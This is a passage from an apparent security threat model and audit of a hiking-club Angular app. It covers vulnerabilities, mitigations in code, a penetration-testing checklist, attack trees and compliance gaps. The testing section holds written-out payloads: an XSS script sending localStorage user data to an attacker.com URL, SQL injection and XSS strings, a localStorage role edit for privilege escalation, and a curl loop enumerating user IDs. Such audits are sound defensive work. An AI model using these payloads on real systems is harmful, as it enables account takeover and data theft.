```typescript
// When backend implemented, vulnerable to:
// SELECT * FROM users WHERE id = ${userId}
```

- **Type:** Injection
- **CWE:** CWE-89 (SQL Injection)
- **Exploitability:** Medium (no backend yet)
- **Fix:** Use parameterized queries, ORM

#### V-INPUT-004: XSS Potential

```typescript
// Profile fields not sanitized
// Could inject: <script>alert(document.cookie)</script>
```

- **Type:** Injection
- **CWE:** CWE-79 (Cross-Site Scripting)
- **Exploitability:** Medium
- **Fix:** Output encoding, CSP headers, Angular's built-in sanitization

### Session Management Vulnerabilities

#### V-SESSION-001: No CSRF Protection

```typescript
// No CSRF tokens on state-changing operations
// POST /api/profile/update
// POST /api/trips/register
```

- **Type:** CSRF
- **CWE:** CWE-352 (Cross-Site Request Forgery)
- **Exploitability:** Medium
- **Fix:** Implement CSRF tokens, SameSite cookies

#### V-SESSION-002: Token Stored in Accessible Location

```typescript
// localStorage accessible to any JavaScript
// Including third-party scripts
```

- **Type:** Broken Authentication
- **CWE:** CWE-539 (Information Exposure Through Persistent Cookies)
- **Exploitability:** Easy (via XSS)
- **Fix:** Use httpOnly secure SameSite cookies

#### V-SESSION-003: No Session Invalidation

```typescript
// No logout mechanism to invalidate token server-side
// Token valid forever even after "logout"
```

- **Type:** Broken Authentication
- **CWE:** CWE-613 (Insufficient Session Expiration)
- **Exploitability:** Medium
- **Fix:** Server-side session management, token revocation

### Business Logic Vulnerabilities

#### V-LOGIC-001: Trip Registration Manipulation

```typescript
// Location: trip-service.ts
registerForTrip(tripId: number, userId: number): Observable<boolean> {
  // Client can register ANY user for ANY trip
  return of(true);
}
```

- **Type:** Broken Access Control
- **CWE:** CWE-840 (Business Logic Errors)
- **Exploitability:** Easy
- **Fix:** Get userId from server session, validate authorization

#### V-LOGIC-002: No Capacity Enforcement

```typescript
// Can register for full trips
// No server-side capacity check
```

- **Type:** Business Logic Error
- **CWE:** CWE-840
- **Exploitability:** Easy
- **Fix:** Server-side capacity validation

#### V-LOGIC-003: Payment Bypass (Future)

```typescript
// When payment implemented, could:
// - Register for paid trips without payment
// - Modify cost to $0
```

- **Type:** Business Logic Error
- **CWE:** CWE-840
- **Exploitability:** Critical (when implemented)
- **Fix:** Server-side payment validation, PCI-DSS compliance

---

## Mitigation Strategies

### Immediate Critical Fixes (Priority 1)

#### 1. Implement Backend API with Server-Side Security

```
┌─────────────────────────────────────────────────┐
│         Required Backend Architecture           │
├─────────────────────────────────────────────────┤
│                                                 │
│  Authentication Layer                           │
│  ├─ JWT with RS256 signing                      │
│  ├─ Refresh token mechanism                     │
│  ├─ Session management                          │
│  └─ Rate limiting                               │
│                                                 │
│  Authorization Layer                            │
│  ├─ Role-based access control (RBAC)            │
│  ├─ Resource-level permissions                  │
│  ├─ Policy enforcement point                    │
│  └─ Audit logging                               │
│                                                 │
│  Validation Layer                               │
│  ├─ Input sanitization                          │
│  ├─ Output encoding                             │
│  ├─ Type validation                             │
│  └─ Business logic validation                   │
│                                                 │
│  Data Layer                                     │
│  ├─ Database with encryption at rest            │
│  ├─ Parameterized queries                       │
│  ├─ Field-level encryption for PHI              │
│  └─ Backup and recovery                         │
└─────────────────────────────────────────────────┘
```

**Implementation Steps:**

1. Create REST API (Node.js/Express, Python/FastAPI, Java/Spring Boot)
2. Implement JWT authentication with signing
3. Add authorization middleware
4. Move all business logic to backend
5. Add input validation on all endpoints
6. Implement audit logging

**Timeline:** 2-4 weeks
**Cost:** High
**Impact:** Resolves 15+ critical vulnerabilities

#### 2. Remove Sensitive Data from Client-Side Storage

```typescript
// ❌ BEFORE (Current)
localStorage.setItem('ghc_user', JSON.stringify(user));
localStorage.setItem('ghc_token', token);

// ✅ AFTER (Secure)
// Store only session ID in httpOnly cookie
// Server maintains session state
document.cookie = "sessionId=xxx; HttpOnly; Secure; SameSite=Strict";

// Fetch user data as needed
this.http.get<User>('/api/user/profile').subscribe(...);
```

**Implementation Steps:**

1. Remove all localStorage usage
2. Implement httpOnly cookies
3. Create session management backend
4. Fetch user data on demand (don't cache sensitive fields)

**Timeline:** 1 week
**Cost:** Medium
**Impact:** Resolves V-DATA-001, I1

#### 3. Implement Cryptographically Secure Tokens

```typescript
// ❌ BEFORE (Predictable)
private generateToken(userId: number): string {
  return `token_${userId}_${Date.now()}`;
}

// ✅ AFTER (Secure JWT)
import * as jwt from 'jsonwebtoken';

private generateToken(user: User): string {
  const payload = {
    sub: user.id,
    email: user.email,
    role: user.role,
    iat: Date.now(),
    exp: Date.now() + (30 * 60 * 1000) // 30 min
  };
  return jwt.sign(payload, PRIVATE_KEY, { algorithm: 'RS256' });
}

// Verify on server
jwt.verify(token, PUBLIC_KEY);
```

**Implementation Steps:**

1. Generate RSA key pair
2. Implement JWT signing and verification
3. Add expiration and refresh tokens
4. Implement token revocation list

**Timeline:** 1 week
**Cost:** Low
**Impact:** Resolves S1, E4

### High Priority Fixes (Priority 2)

#### 4. Implement Server-Side Authorization

```typescript
// Backend middleware
function requireRole(role: string) {
  return (req, res, next) => {
    const token = verifyJWT(req.headers.authorization);
    if (!token || token.role !== role) {
      return res.status(403).json({ error: "Forbidden" });
    }
    req.user = token;
    next();
  };
}

// Protected routes
app.get("/api/admin/members", requireRole("admin"), (req, res) => {
  // Only admins can access
});

app.put("/api/users/:id", (req, res) => {
  // Verify user owns resource
  if (req.user.id !== parseInt(req.params.id) && !req.user.isAdmin) {
    return res.status(403).json({ error: "Forbidden" });
  }
  // Process update
});
```

**Implementation Steps:**

1. Create authorization middleware
2. Protect all endpoints
3. Implement resource ownership checks
4. Remove all client-side guards (keep for UX only)

**Timeline:** 1-2 weeks
**Cost:** Medium
**Impact:** Resolves E1, E2, E3, T1, T2, T3

#### 5. Add Rate Limiting

```typescript
// Using express-rate-limit
import rateLimit from "express-rate-limit";

// Login rate limiting
const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // 5 attempts
  message: "Too many login attempts, please try again later",
  standardHeaders: true,
  legacyHeaders: false,
});

app.post("/api/auth/login", loginLimiter, loginHandler);

// API rate limiting
const apiLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 100,
  message: "Too many requests",
});

app.use("/api/", apiLimiter);
```

**Implementation Steps:**

1. Install rate limiting library
2. Configure limits per endpoint
3. Implement IP+ account-based limiting
4. Add CAPTCHA after threshold

**Timeline:** 3-5 days
**Cost:** Low
**Impact:** Resolves S4, D1, D2

#### 6. Enforce Strong Password Policy

```typescript
// Backend validation
function validatePassword(password: string): boolean {
  const minLength = 12;
  const hasUpper = /[A-Z]/.test(password);
  const hasLower = /[a-z]/.test(password);
  const hasNumber = /\d/.test(password);
  const hasSpecial = /[!@#$%^&*]/.test(password);

  if (password.length < minLength) {
    throw new Error("Password must be at least 12 characters");
  }
  if (!hasUpper || !hasLower || !hasNumber || !hasSpecial) {
    throw new Error(
      "Password must contain uppercase, lowercase, number, and special character",
    );
  }

  // Check against common passwords
  if (COMMON_PASSWORDS.includes(password.toLowerCase())) {
    throw new Error("Password is too common");
  }

  return true;
}

// Hash with bcrypt
import bcrypt from "bcrypt";
const hashedPassword = await bcrypt.hash(password, 12);
```

**Implementation Steps:**

1. Implement password validation backend
2. Hash passwords with bcrypt (cost factor 12+)
3. Implement common password blacklist
4. Add password strength meter in UI
5. Require password change for demo accounts

**Timeline:** 1 week
**Cost:** Low
**Impact:** Resolves S3

### Medium Priority Fixes (Priority 3)

#### 7. Implement CSRF Protection

```typescript
// Backend: Generate CSRF token
import csrf from "csurf";
const csrfProtection = csrf({ cookie: true });

app.get("/api/csrf-token", csrfProtection, (req, res) => {
  res.json({ csrfToken: req.csrfToken() });
});

app.post("/api/profile/update", csrfProtection, (req, res) => {
  // Automatically validates CSRF token
});

// Frontend: Include CSRF token
this.http.post("/api/profile/update", data, {
  headers: { "X-CSRF-Token": csrfToken },
});
```

**Implementation Steps:**

1. Implement CSRF token generation
2. Include tokens in forms
3. Validate tokens server-side
4. Use SameSite cookie attribute

**Timeline:** 3-5 days
**Cost:** Low
**Impact:** Resolves T5, V-SESSION-001

#### 8. Add Comprehensive Audit Logging

```typescript
// Audit log structure
interface AuditLog {
  timestamp: Date;
  userId: number;
  action: string;
  resource: string;
  resourceId: number;
  changes?: object;
  ipAddress: string;
  userAgent: string;
  result: 'success' | 'failure';
  reason?: string;
}

// Middleware to log all actions
function auditLog(action: string) {
  return (req, res, next) => {
    const log: AuditLog = {
      timestamp: new Date(),
      userId: req.user.id,
      action,
      resource: req.baseUrl,
      resourceId: req.params.id,
      ipAddress: req.ip,
      userAgent: req.headers['user-agent'],
      result: 'success'
    };

    // Log to database or SIEM
    auditLogger.log(log);
    next();
  };
}

// Use on protected routes
app.delete('/api/trips/:id', requireAuth, auditLog('DELETE_TRIP'), ...);
```

**Implementation Steps:**

1. Design audit log schema
2. Implement logging middleware
3. Log all authentication events
4. Log all data modifications
5. Store logs securely (separate database)
6. Implement log rotation and retention

**Timeline:** 1 week
**Cost:** Medium
**Impact:** Resolves R1, R2

#### 9. Implement Multi-Factor Authentication

```typescript
// Two-factor authentication with TOTP
import speakeasy from "speakeasy";
import QRCode from "qrcode";

// Generate secret for user
const secret = speakeasy.generateSecret({
  name: "Georgia Hiking Club (user@email.com)",
});

// Generate QR code
const qrCode = await QRCode.toDataURL(secret.otpauth_url);

// Verify token
const verified = speakeasy.totp.verify({
  secret: user.totpSecret,
  encoding: "base32",
  token: userProvidedToken,
  window: 2, // Allow 2 time steps
});
```

**Implementation Steps:**

1. Add TOTP library
2. Generate secrets for users
3. Create enrollment flow with QR code
4. Validate TOTP on login
5. Provide backup codes
6. Support authenticator apps (Google Authenticator, Authy)

**Timeline:** 1-2 weeks
**Cost:** Medium
**Impact:** Resolves S2

### Low Priority / Long-Term Fixes

#### 10. Add Security Headers

```typescript
// Using helmet.js
import helmet from "helmet";

app.use(
  helmet({
    contentSecurityPolicy: {
      directives: {
        defaultSrc: ["'self'"],
        scriptSrc: ["'self'"],
        styleSrc: ["'self'", "'unsafe-inline'"], // Angular requires inline styles
        imgSrc: ["'self'", "data:", "https:"],
        connectSrc: ["'self'"],
        fontSrc: ["'self'"],
        objectSrc: ["'none'"],
        upgradeInsecureRequests: [],
      },
    },
    hsts: {
      maxAge: 31536000,
      includeSubDomains: true,
      preload: true,
    },
    frameguard: { action: "deny" },
    noSniff: true,
    xssFilter: true,
  }),
);
```

**Headers to Add:**

- `Content-Security-Policy`
- `Strict-Transport-Security`
- `X-Frame-Options: DENY`
- `X-Content-Type-Options: nosniff`
- `Referrer-Policy: no-referrer`
- `Permissions-Policy`

**Timeline:** 2-3 days
**Cost:** Low
**Impact:** Defense in depth

#### 11. Implement Email Notifications

```typescript
// Send email on important actions
async function sendRegistrationConfirmation(user: User, trip: Trip) {
  await emailService.send({
    to: user.email,
    subject: `Confirmed: ${trip.title}`,
    template: "trip-registration",
    data: { user, trip },
  });
}

// Notify on security events
async function sendSecurityAlert(user: User, event: string) {
  await emailService.send({
    to: user.email,
    subject: "Security Alert: Unusual Activity",
    template: "security-alert",
    data: { user, event, timestamp: new Date() },
  });
}
```

**Timeline:** 1 week
**Cost:** Low (if using service like SendGrid)
**Impact:** Resolves R3, improves accountability

---

## Testing Scenarios

### Penetration Testing Checklist

#### Authentication Testing

- [ ] **Test weak passwords**
  - Try common passwords (password123, qwerty, 123456)
  - Test password complexity bypass
- [ ] **Brute force attack**
  - Automate login attempts with Hydra or custom script
  - Verify no rate limiting
  - Test account lockout (should fail)
- [ ] **Token manipulation**
  - Capture token from localStorage
  - Analyze token format
  - Generate predictable tokens
  - Test token expiration (should fail - no expiration)
- [ ] **Session hijacking**
  - Steal token via XSS
  - Replay token in different browser
  - Test if logout invalidates token (should fail)

#### Authorization Testing

- [ ] **Privilege escalation**
  ```javascript
  // Test in browser console
  let user = JSON.parse(localStorage.getItem("ghc_user"));
  user.role = "admin";
  localStorage.setItem("ghc_user", JSON.stringify(user));
  // Navigate to /admin/members
  ```
- [ ] **Guard bypass**
  - Modify guard code in browser debugger
  - Use browser extension to bypass
  - Direct navigation to protected routes
- [ ] **IDOR testing**
  ```javascript
  // Test accessing other users
  http.get("/api/users/1"); // Your ID
  http.get("/api/users/2"); // Other user (should fail but won't)
  http.get("/api/users/999"); // Enumerate users
  ```

#### Data Exposure Testing

- [ ] **localStorage inspection**
  ```javascript
  console.log(localStorage.getItem("ghc_token"));
  console.log(localStorage.getItem("ghc_user"));
  // Extract all tokens and user data
  ```
- [ ] **Admin data extraction**
  - Escalate to admin
  - Navigate to /admin/members
  - Extract all PHI/PII
  - Test export functionality
- [ ] **XSS for data theft**
  ```javascript
  // Inject in profile field
  <script>
    fetch('https://attacker.com/steal?data=' +
    btoa(localStorage.getItem('ghc_user')));
  </script>
  ```

#### Input Validation Testing

- [ ] **SQL injection (future)**
  ```sql
  -- If backend existed
  email: admin' OR '1'='1
  tripId: 1' UNION SELECT * FROM users--
  ```
- [ ] **XSS injection**
  ```html
  <!-- In profile fields -->
  <script>
    alert(document.cookie);
  </script>
  <img src="x" onerror="alert(1)" />
  <iframe src="javascript:alert('XSS')"></iframe>
  ```
- [ ] **Registration manipulation**
  ```javascript
  // Intercept registerForTrip call
  tripService.registerForTrip(1, 999); // Register someone else
  tripService.registerForTrip(100, 1); // Non-existent trip
  ```

#### Business Logic Testing

- [ ] **Bypass trip capacity**
  - Register for trip showing (25/25) full
  - Register multiple times for same trip
  - Test waitlist bypass
- [ ] **Future payment bypass**
  - Register for trip with cost: $1500
  - Test if payment is validated
  - Modify trip cost to $0
- [ ] **Trip manipulation**
  ```javascript
  // Delete trips
  tripService.deleteTrip(1);
  // Modify trip details
  tripService.updateTrip(1, { cost: 0, maxParticipants: 1000 });
  ```

### Automated Scanning

#### OWASP ZAP

```bash
# Start ZAP proxy
docker run -u zap -p 8080:8080 \
  owasp/zap2docker-stable zap-webswing.sh

# Run automated scan
zap-cli quick-scan http://localhost:8080

# Active scan
zap-cli active-scan http://localhost:8080

# Generate report
zap-cli report -o zap-report.html -f html
```

#### Burp Suite

1. Configure browser to use Burp proxy (127.0.0.1:8080)
2. Browse application to build site map
3. Run active scanner on all endpoints
4. Test authentication bypass with Intruder
5. Check for information disclosure in responses

#### Nikto

```bash
# Web server vulnerability scan
nikto -h http://localhost:8080 -o nikto-report.html
```

### Manual Testing Tools

#### Browser Developer Tools

```javascript
// Useful console commands
// 1. Inspect localStorage
Object.keys(localStorage).forEach((k) =>
  console.log(k, localStorage.getItem(k)),
);

// 2. Intercept HTTP requests
// (Use Network tab to modify/replay requests)

// 3. Access Angular services
let injector = ng.probe(document.body).injector;
let authService = injector.get("AuthService");
let tripService = injector.get("TripService");

// 4. Bypass guards
// Set breakpoint in guard function, modify return value
```

#### Postman/Curl

```bash
# Test without frontend
# Login
curl -X POST http://localhost:8080/api/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@hikingclub.com","password":"password123"}'

# Access protected endpoint
curl http://localhost:8080/api/admin/members \
  -H 'X-Auth-Token: token_1_1738454400000'

# IDOR test
for i in {1..100}; do
  curl http://localhost:8080/api/users/$i \
    -H 'X-Auth-Token: token_3_1738454400000'
done
```

---

## References

### OWASP Resources

- [OWASP Top 10 2021](https://owasp.org/Top10/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP Threat Modeling](https://owasp.org/www-community/Threat_Modeling)
- [OWASP ASVS](https://owasp.org/www-project-application-security-verification-standard/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)

### CWE References

- [CWE-20: Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html)
- [CWE-79: Cross-Site Scripting](https://cwe.mitre.org/data/definitions/79.html)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [CWE-200: Exposure of Sensitive Information](https://cwe.mitre.org/data/definitions/200.html)
- [CWE-287: Improper Authentication](https://cwe.mitre.org/data/definitions/287.html)
- [CWE-352: Cross-Site Request Forgery](https://cwe.mitre.org/data/definitions/352.html)
- [CWE-602: Client-Side Security Enforcement](https://cwe.mitre.org/data/definitions/602.html)

### Security Standards

- [NIST SP 800-63B: Digital Identity Guidelines](https://pages.nist.gov/800-63-3/)
- [PCI DSS v4.0](https://www.pcisecuritystandards.org/)
- [ISO/IEC 27001: Information Security Management](https://www.iso.org/isoiec-27001-information-security.html)

### Framework Documentation

- [Angular Security Guide](https://angular.dev/best-practices/security)
- [OWASP Angular Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Angular_Security_Cheat_Sheet.html)
- [Docker Security Best Practices](https://docs.docker.com/develop/security-best-practices/)

### Tools

- [OWASP ZAP](https://www.zaproxy.org/)
- [Burp Suite](https://portswigger.net/burp)
- [Nikto](https://github.com/sullo/nikto)
- [SQLMap](https://sqlmap.org/)
- [BeEF (Browser Exploitation Framework)](https://beefproject.com/)

---

## Appendix A: Attack Trees

### Privilege Escalation Attack Tree

```mermaid
graph TD
    A[🎯 Gain Admin Access] --> B[Modify localStorage]
    A --> C[Forge Admin Token]

    B --> D[Direct Manipulation<br/>• Browser DevTools<br/>• Set role='admin']

    C --> E[Token Prediction<br/>• Analyze Format<br/>• Generate Valid Token]
    E --> F[Bypass Admin Guard<br/>• Modify Guard Code<br/>• Direct Navigation]

    style A fill:#ffebee,stroke:#c62828,stroke-width:3px,color:#000
    style B fill:#e3f2fd,stroke:#1565c0,stroke-width:2px,color:#000
    style C fill:#e3f2fd,stroke:#1565c0,stroke-width:2px,color:#000
    style D fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
    style E fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
    style F fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
```

### Data Exfiltration Attack Tree

```mermaid
graph TD
    A[🎯 Extract All Member PHI/PII] --> B[Escalate to Admin]
    A --> C[XSS to Steal Data]

    B --> D[Access /admin/members]
    D --> E[Scrape All Member Data]

    C --> F[Inject Payload in<br/>Profile Field]
    F --> G[Exfiltrate via<br/>External Request]

    style A fill:#ffebee,stroke:#c62828,stroke-width:3px,color:#000
    style B fill:#e3f2fd,stroke:#1565c0,stroke-width:2px,color:#000
    style C fill:#e3f2fd,stroke:#1565c0,stroke-width:2px,color:#000
    style D fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
    style E fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
    style F fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
    style G fill:#f5f5f5,stroke:#616161,stroke-width:2px,color:#000
```

---

## Appendix B: Compliance Gap Analysis

### GDPR Compliance Gaps

| Requirement                            | Status             | Gap                      | Priority |
| -------------------------------------- | ------------------ | ------------------------ | -------- |
| **Art. 32: Security of Processing**    | ❌ Non-compliant   | No encryption, weak auth | Critical |
| **Art. 5: Data Minimization**          | ⚠️ Partial         | Admin sees all data      | High     |
| **Art. 15: Right of Access**           | ❌ Not implemented | No data export           | Medium   |
| **Art. 17: Right to Erasure**          | ❌ Not implemented | No deletion              | Medium   |
| **Art. 33: Breach Notification**       | ❌ Not implemented | No detection             | High     |
| **Art. 25: Data Protection by Design** | ❌ Non-compliant   | Security not built-in    | Critical |

### HIPAA Compliance Gaps (if PHI is considered medical records)

| Standard                                 | Status     | Gap                           | Priority |
| ---------------------------------------- | ---------- | ----------------------------- | -------- |
| **§164.312(a)(1) Access Control**        | ❌ Failed  | Client-side only              | Critical |
| **§164.312(a)(2)(i) Unique User ID**     | ⚠️ Partial | Weak authentication           | High     |
| **§164.312(b) Audit Controls**           | ❌ Failed  | No audit logs                 | High     |
| **§164.312(c)(1) Integrity**             | ❌ Failed  | No integrity checks           | High     |
| **§164.312(d) Encryption**               | ❌ Failed  | No encryption at rest/transit | Critical |
| **§164.312(e)(1) Transmission Security** | ❌ Failed  | HTTP allowed                  | Critical |

### PCI DSS Gaps (for future payment features)

| Requirement                     | Status     | Gap                      | Priority |
| ------------------------------- | ---------- | ------------------------ | -------- |
| **Req 2: Default Passwords**    | ❌ Failed  | password123 used         | Critical |
| **Req 4: Encrypt Transmission** | ⚠️ Partial | TLS not enforced         | Critical |
| **Req 6: Secure Applications**  | ❌ Failed  | Multiple vulnerabilities | Critical |
| **Req 8: Access Control**       | ❌ Failed  | Weak authentication      | Critical |
| **Req 10: Logging**             | ❌ Failed  | No audit trails          | High     |

---
